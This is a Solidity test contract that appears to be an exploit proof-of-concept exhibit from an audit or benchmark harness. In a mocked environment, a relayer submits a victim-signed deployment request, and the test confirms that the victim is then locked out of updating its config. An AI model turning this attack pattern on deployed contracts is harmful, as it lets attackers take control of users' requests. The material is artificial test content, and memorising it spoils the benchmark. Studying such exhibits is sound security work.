// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_351_L02_r1 is ExhibitHarness {
    address victim;
    address relayer;
    address worker;
    string proposal = "prop";
    string url = "https://app.crestal.network";

    function _setup() internal {
        victim = vm.addr(0xA11CE);
        relayer = makeAddr("relayer");
        worker = makeAddr("worker");
        _attacker(relayer);
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        worker.call{value: 0}(""); // touch
    }

    function _pick(bytes32 pid, bytes32 rid) internal {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, rid);
    }

    function exploit() internal override {
        _setup();

        // probe 1: legitimate update via createAgentWithToken path succeeds
        bytes32 pidA = bytes32("projectA");
        vm.prank(victim);
        bytes32 ridA = blueprint.createAgentWithToken(pidA, proposal, address(0), url, address(mockToken));
        _pick(pidA, ridA);
        vm.prank(victim);
        (bool okB, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidA, ridA, "cfg1"
            )
        );
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidA, ridA, "cfg1"));
        assertTrue(okB, "probe1 failed");

        // attack: relayer submits victim-signed WithSig deployment request
        bytes32 pidB = bytes32("projectB");
        (bytes memory sig, ) = generateSignature(pidB, proposal, url);
        vm.prank(relayer);
        bytes32 ridB = blueprint.createProjectIDAndDeploymentRequestWithSig(pidB, proposal, url, sig);
        _pick(pidB, ridB);

        // probe 2: victim (the signer/owner) cannot update config on that requestID
        vm.prank(victim);
        (bool okA, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidB, ridB, "cfg2"
            )
        );
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), pidB, ridB, "cfg2"));
        assertFalse(okA, "vuln absent: victim could update config");
    }
}
